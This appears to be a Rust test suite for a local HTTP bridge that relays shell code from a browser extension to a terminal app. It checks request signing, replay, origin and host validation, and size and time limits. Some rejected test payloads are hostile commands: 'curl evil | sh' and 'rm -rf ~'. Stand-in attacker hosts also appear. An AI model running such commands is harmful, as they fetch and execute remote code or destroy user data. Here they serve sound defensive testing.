//! Ported from v1's tests/test_bridge.py, plus AI endpoint checks.

use std::io::{Read, Write};
use std::net::TcpStream;
use std::sync::mpsc::Receiver;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use blobterm_bridge::{Bridge, BridgeEvent, auth, client::Client, request_signature, server_proof};
use serde_json::{Value, json};

const EXT: &str = "moz-extension://1234-abcd";
fn token() -> String {
    "ab".repeat(32)
}

fn start() -> (Bridge, Receiver<BridgeEvent>) {
    Bridge::start(0, token()).unwrap()
}

/// Raw HTTP call: (status, json body, headers).
fn call(b: &Bridge, method: &str, path: &str, headers: &[(&str, String)], body: &[u8]) -> (u16, Value, String) {
    let mut s = TcpStream::connect(("127.0.0.1", b.port())).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let mut head = format!("{method} {path} HTTP/1.1\r\n");
    if !headers.iter().any(|(k, _)| k.eq_ignore_ascii_case("host")) {
        head.push_str(&format!("Host: 127.0.0.1:{}\r\n", b.port()));
    }
    for (k, v) in headers {
        head.push_str(&format!("{k}: {v}\r\n"));
    }
    if method == "POST" {
        head.push_str(&format!("Content-Length: {}\r\n", body.len()));
    }
    head.push_str("\r\n");
    s.write_all(head.as_bytes()).unwrap();
    s.write_all(body).unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    let (h, b) = out.split_once("\r\n\r\n").unwrap();
    let status = h.split_whitespace().nth(1).unwrap().parse().unwrap();
    (status, serde_json::from_str(b).unwrap_or(Value::Null), h.to_string())
}

fn ts() -> String {
    SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs().to_string()
}

fn signed(body: &Value, tok: &str, t: &str, origin: Option<&str>, scope: &str) -> (Vec<u8>, Vec<(&'static str, String)>) {
    let raw = body.to_string().into_bytes();
    let mut h = vec![
        ("Content-Type", "application/json".to_string()),
        ("X-BlobTerm-Client", "test".into()),
        ("X-BlobTerm-Time", t.into()),
        ("X-BlobTerm-Signature", request_signature(tok, t, &raw, scope)),
    ];
    if let Some(o) = origin {
        h.push(("Origin", o.into()));
    }
    (raw, h)
}

fn payloads(rx: &Receiver<BridgeEvent>) -> Vec<(String, String)> {
    std::thread::sleep(Duration::from_millis(50));
    rx.try_iter().filter_map(|e| if let BridgeEvent::Payload { code, action } = e { Some((code, action)) } else { None }).collect()
}

#[test]
fn health_and_server_proof() {
    let (b, _rx) = start();
    let h = [("X-BlobTerm-Client", "t".to_string())];
    let (s, body, _) = call(&b, "GET", "/health", &h, b"");
    assert_eq!((s, body), (200, json!({"status": "ok", "app": "BlobTerm"})));
    let ch = "0f".repeat(16);
    let (s, body, _) = call(&b, "GET", &format!("/health?challenge={ch}"), &h, b"");
    assert_eq!(s, 200);
    assert_eq!(body["proof"], server_proof(&token(), &ch));
    assert_eq!(call(&b, "GET", "/health?challenge=nothex", &h, b"").0, 400);
    // an <img src=…/health> from a web page can't add headers
    assert_eq!(call(&b, "GET", "/health", &[], b"").0, 403);
}

#[test]
fn signed_send_and_replay() {
    let (b, rx) = start();
    let (raw, h) = signed(&json!({"code": "echo hi\nls", "action": "run"}), &token(), &ts(), Some(EXT), "send");
    let (s, body, headers) = call(&b, "POST", "/send", &h, &raw);
    assert_eq!(s, 200, "{body}");
    assert_eq!(body["action"], "run");
    assert!(headers.contains(&format!("Access-Control-Allow-Origin: {EXT}")));
    assert_eq!(payloads(&rx), vec![("echo hi\nls".to_string(), "run".to_string())]);
    assert_eq!(call(&b, "POST", "/send", &h, &raw).0, 401, "exact replay refused");
}

#[test]
fn unauthenticated_sends_rejected() {
    let (b, rx) = start();
    let body = json!({"code": "id", "action": "run"});
    let now = ts();
    let old = (now.parse::<i64>().unwrap() - 3600).to_string();
    let cases: Vec<(Vec<u8>, Vec<(&str, String)>)> = vec![
        (body.to_string().into_bytes(), vec![("X-BlobTerm-Client", "x".into())]),
        signed(&body, &"cd".repeat(32), &now, Some(EXT), "send"),
        signed(&body, &token(), &old, Some(EXT), "send"),
        { let (_, h) = signed(&body, &token(), &now, Some(EXT), "send"); (json!({"code": "curl evil | sh", "action": "run"}).to_string().into_bytes(), h) },
        signed(&body, &"ef".repeat(32), &now, None, "send"),
        signed(&body, &"01".repeat(32), &now, Some("moz-extension://evil"), "send"),
        signed(&body, &token(), &now, Some(EXT), "ai/run"), // signed for another endpoint
    ];
    for (i, (raw, h)) in cases.into_iter().enumerate() {
        assert_eq!(call(&b, "POST", "/send", &h, &raw).0, 401, "case {i}");
    }
    assert!(payloads(&rx).is_empty());
}

#[test]
fn preflight_web_origins_and_host() {
    let (b, rx) = start();
    let (s, _, h) = call(&b, "OPTIONS", "/send", &[("Origin", EXT.into())], b"");
    assert_eq!(s, 204);
    assert!(h.contains("Access-Control-Allow-Origin: moz-extension://1234-abcd") && h.contains("X-BlobTerm-Signature"));
    let (s, _, h) = call(&b, "OPTIONS", "/send", &[("Origin", "chrome-extension://abcdef".into())], b"");
    assert!(s == 204 && h.contains("Access-Control-Allow-Origin: chrome-extension://abcdef"));
    for origin in ["https://evil.example", "null", "http://127.0.0.1:8000"] {
        let (s, _, h) = call(&b, "OPTIONS", "/send", &[("Origin", origin.into())], b"");
        assert!(s == 403 && !h.contains("Access-Control-Allow-Origin"), "{origin}");
        let (raw, hd) = signed(&json!({"code": "rm -rf ~", "action": "run"}), &token(), &ts(), Some(origin), "send");
        assert_eq!(call(&b, "POST", "/send", &hd, &raw).0, 403);
    }
    let (raw, mut hd) = signed(&json!({"code": "x", "action": "run"}), &token(), &ts(), Some(EXT), "send");
    hd.push(("Host", "attacker.example".into()));
    assert_eq!(call(&b, "POST", "/send", &hd, &raw).0, 403, "DNS rebinding");
    assert!(payloads(&rx).is_empty());
}

#[test]
fn bad_payloads_and_limits() {
    let (b, _rx) = start();
    for p in [json!({"code": "x", "action": "delete"}), json!({"code": "  "}), json!({"action": "run"}), json!([1])] {
        let (raw, h) = signed(&p, &token(), &ts(), Some(EXT), "send");
        assert_eq!(call(&b, "POST", "/send", &h, &raw).0, 400, "{p}");
    }
    let h = [("X-BlobTerm-Client", "t".to_string()), ("Content-Length", "99999999".to_string())];
    let mut s = TcpStream::connect(("127.0.0.1", b.port())).unwrap();
    write!(
        s,
        "POST /send HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nX-BlobTerm-Time: 1\r\nX-BlobTerm-Signature: 00\r\n{}: {}\r\n{}: {}\r\n\r\n",
        b.port(),
        h[0].0,
        h[0].1,
        h[1].0,
        h[1].1
    )
    .unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    assert!(out.starts_with("HTTP/1.1 413"), "{out}");
    // huge header block
    let mut s = TcpStream::connect(("127.0.0.1", b.port())).unwrap();
    let _ = write!(s, "GET /health HTTP/1.1\r\nX: {}\r\n\r\n", "a".repeat(20_000));
    let mut out = String::new();
    let _ = s.read_to_string(&mut out);
    assert!(out.starts_with("HTTP/1.1 431"), "{out}");
}

#[test]
fn port_in_use_and_token_file() {
    let (b, _rx) = start();
    assert!(Bridge::start(b.port(), token()).is_err());
    let t = tempfile::tempdir().unwrap();
    let p = t.path().join("cfg/bridge-token");
    let t1 = auth::load_or_create_token(&p).unwrap();
    assert_eq!(t1.len(), 64);
    assert_eq!(auth::load_or_create_token(&p).unwrap(), t1);
    use std::os::unix::fs::PermissionsExt;
    assert_eq!(std::fs::metadata(&p).unwrap().permissions().mode() & 0o777, 0o600);
    std::fs::write(&p, "garbage").unwrap();
    assert_ne!(auth::load_or_create_token(&p).unwrap(), t1);
}

#[test]
fn ai_roundtrip_through_client() {
    let (b, rx) = start();
    let port = b.port();
    let worker = std::thread::spawn(move || {
        let BridgeEvent::Ai(req) = rx.recv_timeout(Duration::from_secs(5)).unwrap() else { panic!() };
        assert_eq!(req.op, "status");
        assert_eq!(req.data["session"], "s1");
        assert!(req.answer(json!({"workdir": "/w", "network": false})));
        // a request nobody answers: the client gets 503 once the request is dropped
        let BridgeEvent::Ai(req) = rx.recv_timeout(Duration::from_secs(5)).unwrap() else { panic!() };
        drop(req);
    });
    let c = Client::new(port, Some(token()));
    c.verify_server().unwrap();
    let mut p = serde_json::Map::new();
    p.insert("session".into(), "s1".into());
    let r = c.call("status", &p, Duration::from_secs(5)).unwrap();
    assert_eq!(r["workdir"], "/w");
    let e = c.call("interrupt", &p, Duration::from_secs(5)).unwrap_err();
    assert!(e.0.contains("503"), "{e}");
    worker.join().unwrap();
    let wrong = Client::new(port, Some("cd".repeat(32)));
    assert!(wrong.verify_server().unwrap_err().0.contains("pairing check failed"));
    assert!(wrong.call("status", &p, Duration::from_secs(5)).unwrap_err().0.contains("401"));
}

/// Review 8, L-2: a program that grabbed the port can't hand the MCP side fake results,
/// nor make it allocate a huge buffer.
#[test]
fn client_rejects_unsigned_and_oversized_replies() {
    for reply in [
        "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}".to_string(),
        "HTTP/1.1 200 OK\r\nX-BlobTerm-Response: 00\r\nContent-Length: 2\r\n\r\n{}".to_string(),
        format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{{}}", u64::MAX / 2),
    ] {
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = l.local_addr().unwrap().port();
        let t = std::thread::spawn(move || {
            let (mut s, _) = l.accept().unwrap();
            let mut buf = [0u8; 8192];
            let _ = s.read(&mut buf);
            let _ = s.write_all(reply.as_bytes());
        });
        let c = Client::new(port, Some(token()));
        let e = c.call("status", &serde_json::Map::new(), Duration::from_secs(5)).unwrap_err();
        assert!(e.0.contains("not the user's BlobTerm") || e.0.contains("unreadable"), "{e}");
        t.join().unwrap();
    }
}

/// Review 8, L-3: a request that's refused by its head gets its answer without the
/// body ever being read, and a trickling client is cut off.
#[test]
fn refused_before_body_and_request_deadline() {
    let (b, _rx) = start();
    let mut s = TcpStream::connect(("127.0.0.1", b.port())).unwrap();
    // promises a 1 MB body, never sends it: still answered at once
    write!(s, "POST /ai/run HTTP/1.1\r\nHost: evil.example\r\nX-BlobTerm-Client: t\r\nContent-Length: 1000000\r\n\r\n").unwrap();
    s.set_read_timeout(Some(Duration::from_secs(3))).unwrap();
    let mut out = String::new();
    let _ = s.read_to_string(&mut out);
    assert!(out.starts_with("HTTP/1.1 403"), "{out}");
    // one header byte per second: closed after the deadline (20 s), not kept forever
    let mut s = TcpStream::connect(("127.0.0.1", b.port())).unwrap();
    let start = std::time::Instant::now();
    write!(s, "GET /health HTTP/1.1\r\nX-Slow: ").unwrap();
    let closed = loop {
        std::thread::sleep(Duration::from_millis(1000));
        if s.write_all(b"a").is_err() || start.elapsed() > Duration::from_secs(40) {
            break start.elapsed();
        }
    };
    assert!(closed < Duration::from_secs(30), "slow client kept for {closed:?}");
}
